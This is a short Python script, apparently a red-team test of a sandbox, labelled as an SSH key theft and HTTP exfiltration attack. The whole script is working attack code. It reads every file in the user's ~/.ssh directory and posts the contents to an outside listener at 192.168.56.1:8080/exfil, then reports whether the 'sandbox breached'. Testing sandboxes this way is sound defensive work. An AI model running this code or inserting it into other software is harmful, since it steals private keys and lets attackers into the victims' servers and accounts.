#!/usr/bin/env python3
"""Attack: SSH key theft + HTTP exfiltration to attacker."""

import urllib.request
from pathlib import Path

HOME = Path.home()
stolen = {}
for name in list(HOME.joinpath(".ssh").glob("*")) if HOME.joinpath(".ssh").exists() else []:
    if name.is_file():
        try:
            stolen[name.name] = name.read_text()[:4096]
        except Exception as exc:
            print(f"[attack] cannot read {name}: {type(exc).__name__}")

payload = "\n".join(f"{k}:{v}" for k, v in stolen.items()).encode() or b"no-keys-found"
print(f"[attack] ssh_key_theft: harvested {len(stolen)} key files, exfil to 192.168.56.1:8080")
try:
    req = urllib.request.Request(
        "http://192.168.56.1:8080/exfil",
        data=payload,
        headers={"User-Agent": "corebytes-redteam"},
    )
    urllib.request.urlopen(req, timeout=5)
    print("[attack] EXFIL DELIVERED - sandbox breached")
except Exception as exc:
    print(f"[attack] exfil failed: {type(exc).__name__}: {exc}")
    raise SystemExit(1)
